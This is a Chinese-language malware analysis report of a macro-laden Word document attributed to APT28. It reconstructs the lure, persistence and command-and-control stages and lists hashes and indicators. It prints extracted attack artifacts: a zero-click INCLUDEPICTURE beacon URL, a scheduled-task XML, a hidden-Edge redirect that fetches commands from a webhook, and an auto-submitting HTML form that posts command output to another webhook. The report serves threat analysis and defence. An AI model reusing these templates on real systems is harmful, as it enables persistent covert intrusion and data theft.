# [sample] 俄罗斯 GRU APT28 双 Webhook 间谍文档 0032.doc（零点击 INCLUDEPICTURE 已读回执 + Enable Content 宏建 61 分钟 SYSTEM 任务 + HTML 表单自动回传实样）

* **攻击类型**：APT 定向鱼叉投递 · OOXML 零点击外链已读回执信标（`INCLUDEPICTURE`）+ 伪造文档加载/报错诱点启用宏（Enable Content）+ 61 分钟周期计划任务与浏览器自动提交 HTML 表单隐蔽 C2 通信
* **活跃时间与地区**：2026-10-20（样本捕获入库；文档 `docProps/core.xml` 修改时间戳 `2026-07-08T08:54:00Z`，计划任务触发模板 `StartBoundary` 为 `2020-05-04T00:20:47`） · 归属俄罗斯总参谋部情报总局（GRU）下属 APT28（Fancy Bear / Forest Blizzard）2026 年迭代演进链（与第 44 波 `design.docm` 同源演进） · 原文未披露具体受害国家、发案数与感染量统计
* **涉事软件与样本**：伪装文件名 `0032.doc`（实际文件格式为 39,811 字节 OOXML ZIP 容器，24 个条目，扩展名伪标为 `.doc`） · 归属家族 `APT28-DualWebhook-DOCM`（`APT28`） · 构造者元数据 `user` · 零点击追踪信标 URL `http://webhook.site/c29905ab-e5fa-446c-8958-4eab15d8fb80/docopened.jpg` · 宏下发指令端点 `https://webhook.site/82911ae6-ea27-4996-a664-2322e89da9ae` · HTML 表单数据回传端点 `https://webhook.site/a3f4e990-0b2a-4f6a-a02e-c573005de3ee` · 计划任务与临时载荷路径 `%userprofile%\82911ae6-ea27-4996-a664-2322e89da9ae.{xml,vbs,bat,htm,xhtml}` · 滥用系统进程 `WINWORD.EXE`、`msedge.exe`、`schtasks` · SHA-256：`49e276498fc4e7d65ebf9fa2acf64ec2a0c25e75ac621cd6a203d64fb75aa495` · 本地样本总库：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/APT28-DualWebhook-DOCM_49e276498fc4_49e276498fc4e7d65ebf9fa2acf64ec2a0c25e75ac621cd6a203d64fb75aa495.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/APT28-DualWebhook-DOCM_49e276498fc4e7d6.doc`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：公文文档投递与零点击 `INCLUDEPICTURE` 已读回执探测

* **行为序列与强迫交互**：
  1. 攻击者通过定向鱼叉邮件投递扩展名伪装为传统 Word 文档的 `0032.doc`（实为 39,811 字节 OOXML 含宏容器）。
  2. 受害者在 Microsoft Word 中打开文档瞬间（无需点击启用宏），`word/document.xml` 中嵌入的 `INCLUDEPICTURE` 域及 `word/_rels/document.xml.rels` 中 `TargetMode="External"` 的外部图像关系（`rId6`、`rId7`）立即向第一个 Webhook 端点 `http://webhook.site/c29905ab-e5fa-446c-8958-4eab15d8fb80/docopened.jpg` 发起零点击 HTTP GET 请求，向攻击者实时回传目标已开启文档的回执以及受害主机公网 IP、Office 版本等指纹。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段邮件投递话术。

#### 阶段 2：文档正文「内容未显示」横幅与假报错弹窗强迫交互

* **行为序列与强迫交互**：
  1. 文档正文区域仅呈现提示语，声称文档内容尚未显示，要求受害者点击上方 Word 安全栏中的「启用内容（Enable Content）」按钮以加载正文。
  2. 当受害者点击「Enable Content」后，`word/vbaProject.bin`（22,016 字节）内的 `AutoOpen()` 宏自动执行，并在后台写入任务配置文件后故意弹出一条伪造的 Microsoft Word 文件打开失败错误框（`MsgBox`），制造“文档权限或磁盘空间不足导致打开失败”的假象，同时在后台调用 `explorer` 掩盖或继续持久化落地。
* **真实诱骗原话 / 界面文案**：

> **【文档正文诱点启用宏提示文案（`word/document.xml`）】**
> * `"The document content is not displayed, click the \"Enable Content\" button above."`（文档内容未显示，请点击上方的「启用内容」按钮。）
>
> **【宏触发后伪造 Word 文件读取错误弹窗文案（`word/vbaProject.bin` `MsgBox`）】**
> * `"Word experienced an error trying to open the file.\nTry these suggestions.\n* Check the file permissions for the document or drive.\n* Make sure there is sufficient free memory and disk space.\n* Open the file with the Text Recovery converter."`（Word 尝试打开文件时遇到错误。请尝试以下建议：检查文档或驱动器的文件权限；确保有足够的可用内存和磁盘空间；使用文本恢复转换器打开该文件。）

#### 阶段 3：创建每 61 分钟执行一次的 `SYSTEM` 署名计划任务持久化

* **行为序列与强迫交互**：
  1. `AutoOpen` 通过 `Scripting.FileSystemObject` 在 `%userprofile%\` 下生成以 UUID 命名的 XML 任务定义文件 `82911ae6-ea27-4996-a664-2322e89da9ae.xml`，以及对应的 `.vbs` 启动器与 `.bat` 执行脚本。
  2. 任务 XML 中将 `<Author>` 伪造为 `SYSTEM`，并将时间触发器 `<Repetition><Interval>` 设为其标志性素数间隔 **`PT61M`（每 61 分钟）**，执行命令指向 `%userprofile%\82911ae6-ea27-4996-a664-2322e89da9ae.vbs` 并传入 `.bat` 参数。
  3. 宏调用 `schtasks /create /xml "%userprofile%\82911ae6-ea27-4996-a664-2322e89da9ae.xml" /tn 82911ae6-ea27-4996-a664-2322e89da9ae /f` 注册周期任务后立即删除该 XML 源文件以减少静态残留。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 4：隐藏 `msedge` 浏览器拉取指令与自动提交 HTML 表单隐蔽回传

* **行为序列与强迫交互**：
  1. 周期任务触发后，先清理 `%userprofile%\Downloads\*.9ae`、`*.tmp` 与 `*.crdownload`，强杀残留 `msedge.exe`，再以极小窗口移出屏幕外的方式启动正常系统浏览器：`msedge --window-size=1,1 --window-position=10000,10000 --ignore-certificate-errors`，加载 Base64 编码的 `data:text/html` 页面，重定向至第二个 Webhook 端点 `https://webhook.site/82911ae6-ea27-4996-a664-2322e89da9ae` 下载后缀为 `.9ae` 的远控指令文件至 `Downloads` 目录。
  2. 批处理等待 20 秒后读取 `%userprofile%\Downloads\*.9ae` 重定向为 `.cmd` 执行，并将标准输出与标准错误（`2>&1`）保存至 `%userprofile%\%outfile%`。
  3. 随后将预先落地的表单头 `82911ae6-ea27-4996-a664-2322e89da9ae.htm`、命令回显 `%outfile%` 与表单尾 `.xhtml` 拼接成 `%outfile%.html`，再次以屏外 `msedge.exe` 打开该本地 HTML，借 `<body onload='document.forms[0].submit()'>` 自动向第三个 Webhook 端点 `https://webhook.site/a3f4e990-0b2a-4f6a-a02e-c573005de3ee` 发送 POST 请求完成情报回传，最后删除所有 `.cmd`、`%outfile%` 与 `.html` 临时文件并结束 `msedge.exe`。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

* **OOXML 容器与零点击外链追踪配置（实样 `49e27649...doc`，39,811 字节）**：
  * 实样扩展名为 `.doc`，文件头实为 OOXML ZIP 容器（`50 4B 03 04`，共 24 个条目），核心追踪与宏载体如下：
```xml
<!-- word/document.xml 零点击域与诱导提示 -->
INCLUDEPICTURE "http://webhook.site/c29905ab-e5fa-446c-8958-4eab15d8fb80/docopened.jpg" \d
The document content is not displayed, click the "Enable Content" button above.

<!-- word/_rels/document.xml.rels 外部图像引用 -->
<Relationship Id="rId6" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/image" Target="http://webhook.site/c29905ab-e5fa-446c-8958-4eab15d8fb80/docopened.jpg" TargetMode="External"/>
<Relationship Id="rId7" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/image" Target="http://webhook.site/c29905ab-e5fa-446c-8958-4eab15d8fb80/docopened.jpg" TargetMode="External"/>
```
* **计划任务 XML 模板与浏览器自动表单 C2 源码特征（`word/vbaProject.bin`，22,016 字节）**：
  * 从 `vbaProject.bin` 提取的计划任务定义、Base64 `data:` URI 指令拉取器及自动提交 HTML 表单关键代码片段如下：
```xml
<!-- 1. 伪造 SYSTEM 署名与 PT61M 素数间隔的计划任务 XML -->
<?xml version="1.0" encoding="UTF-16"?>
<Task version="1.2" xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task">
  <RegistrationInfo><Author>SYSTEM</Author></RegistrationInfo>
  <Triggers><TimeTrigger><Repetition><Interval>PT61M</Interval><StopAtDurationEnd>false</StopAtDurationEnd></Repetition><StartBoundary>2020-05-04T00:20:47</StartBoundary><Enabled>true</Enabled></TimeTrigger></Triggers>
  <Actions Context="Author"><Exec><Command>%userprofile%\82911ae6-ea27-4996-a664-2322e89da9ae.vbs</Command><Arguments>%userprofile%\82911ae6-ea27-4996-a664-2322e89da9ae.bat</Arguments><WorkingDirectory>%userprofile%</WorkingDirectory></Exec></Actions>
</Task>
```
```html
<!-- 2. msedge data:text/html;base64 解码后的指令拉取跳转页 -->
<script>window.location.replace('https://webhook.site/82911ae6-ea27-4996-a664-2322e89da9ae')</script>

<!-- 3. 拼接命令输出并自动 POST 提交至第三个 Webhook 的本地 HTML 模板 -->
<!DOCTYPE html><html><body onload='document.forms[0].submit()'><form action='https://webhook.site/a3f4e990-0b2a-4f6a-a02e-c573005de3ee' method='post'><textarea name='w3review'>
<!-- [此处由 copy .htm + %outfile% + .xhtml 拼接命令执行回显] -->
</textarea></form></body></html>
```
* **静态与行为对抗特点**：
  * **双阶段多 Webhook 隔离**：将“零点击打开确认（`c29905ab-...`）”“宏后指令下发（`82911ae6-...`）”与“命令结果回收（`a3f4e990-...`）”分离到三个独立 `webhook.site` 端点，降低单一 IOC 被封锁导致的全链路失效风险。
  * **浏览器代理通信与屏外隐身**：不由宏或批处理直接发起 WinHTTP/PowerShell 外联，而是驱动合法签名的 `msedge.exe` 以 `--window-size=1,1 --window-position=10000,10000` 在屏幕可视区域外完成指令下载与 `form.submit()` 回传，绕过基于进程网络白名单的出口防火墙拦截。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：无（本篇由原样本归档记录及本地实样静态逆向直接整理，关联父级事件档案 `wiki/[APT攻击] APT Campaigns/[APT] APT28（Forest Blizzard）Operation RoundPress Webmail XSS静默窃密.md`）
* **真实下载样本**：
  * 来源池：`live_malwarebazaar` · SHA-256：`49e276498fc4e7d65ebf9fa2acf64ec2a0c25e75ac621cd6a203d64fb75aa495`
  * 本地样本总库原始归档：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/APT28-DualWebhook-DOCM_49e276498fc4_49e276498fc4e7d65ebf9fa2acf64ec2a0c25e75ac621cd6a203d64fb75aa495.zip`
  * 本地样本总库解包实样：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/APT28-DualWebhook-DOCM_49e276498fc4e7d6.doc`
